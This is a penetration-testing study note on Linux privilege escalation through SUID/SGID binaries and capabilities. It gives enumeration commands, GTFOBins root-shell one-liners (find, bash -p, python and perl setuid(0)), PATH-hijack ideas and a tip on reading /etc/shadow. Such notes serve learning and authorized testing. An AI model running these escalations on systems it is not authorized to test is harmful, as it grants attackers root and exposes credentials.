---
tags: [privesc-linux]
---
# SUID / SGID and Capabilities

> Binaries that run with elevated privileges regardless of who launches them. Find the odd ones, abuse via
> GTFOBins.
> Related: [[Linux PrivEsc MOC]] · [[Sudo Exploitation]]

## What SUID/SGID mean
- **SUID (set-user-ID, `-rwsr-xr-x`)** — the binary runs with the **owner's** privileges, not the caller's. A
  SUID-root binary runs as root even when *you* run it. That's fine for `passwd` (which must edit `/etc/shadow`),
  but dangerous for anything that can be coerced into running arbitrary code or reading/writing files.
- **SGID (`-rwxr-sr-x`)** — same idea for the **group**.

## Find them
```bash
find / -perm -4000 -type f 2>/dev/null        # SUID
find / -perm -2000 -type f 2>/dev/null        # SGID
find / -perm -6000 -type f 2>/dev/null        # both
```
Compare against a "normal" list. Standard SUID binaries (`passwd`, `sudo`, `mount`, `su`, `ping`, `pkexec`,
`newgrp`, `chsh`, `gpasswd`) are expected. **Anything unusual** — `find`, `vim`, `nmap`, `python`, `cp`, `tar`,
`bash`, a custom program, an odd path like `/opt/app/tool` — is your lead.

## Exploit via GTFOBins (the "SUID" section)
For any interesting SUID binary, look it up on **gtfobins.github.io** and use its SUID payload. Because the
binary is already SUID-root, you don't need sudo — just invoke the escape:
```bash
# find (SUID):
./find . -exec /bin/sh -p \; -quit            # -p keeps privileges
# bash (SUID):
./bash -p                                      # -p = don't drop privileges → root shell
# cp (SUID): overwrite /etc/passwd or a root-owned file
# nano/vim/less/more: spawn a shell from the pager
# python (SUID):
./python -c 'import os; os.setuid(0); os.system("/bin/sh")'
```
> `-p` matters: many shells *drop* SUID privileges unless told not to. `bash -p`, `find ... -p`.

## Custom SUID binaries — reverse the logic
A non-standard SUID program is usually the intended path. Investigate:
```bash
strings /opt/suid-binary          # look for called commands, paths, hardcoded logic
ltrace ./suid-binary              # trace library/system calls — see what it runs
```
Common abuses:
- It calls another program **by relative name** (`system("service ...")`) → **PATH hijack**: put your own
  `service` earlier in `$PATH`. → [[PATH and Wildcard Injection]]
- It calls a program with a **full path but you can write to it** → replace it.
- It reads a **config/file you control** → inject.

## Linux capabilities (SUID's fine-grained cousin)
Capabilities grant *specific* root powers to a binary without full SUID. `cap_setuid` is effectively root.
```bash
getcap -r / 2>/dev/null
```
Exploit (GTFOBins "Capabilities" section):
```bash
# python with cap_setuid+ep:
./python -c 'import os; os.setuid(0); os.system("/bin/bash")'
# perl with cap_setuid:
./perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
# openssl / tar / others with the right cap → file read/write or exec
```
`cap_dac_read_search` → read any file (grab `/etc/shadow`). `cap_setuid` → become root directly.

## Pitfalls  #rabbit-hole
- Forgetting `-p`/`os.setuid(0)` → the shell drops privileges and you're still you.
- Ignoring **capabilities** because you only checked SUID — always `getcap -r /` too.
- A custom SUID binary that's *not* obviously exploitable → `strings`/`ltrace` it before giving up; the vector
  is usually a relative-path call or a writable dependency.
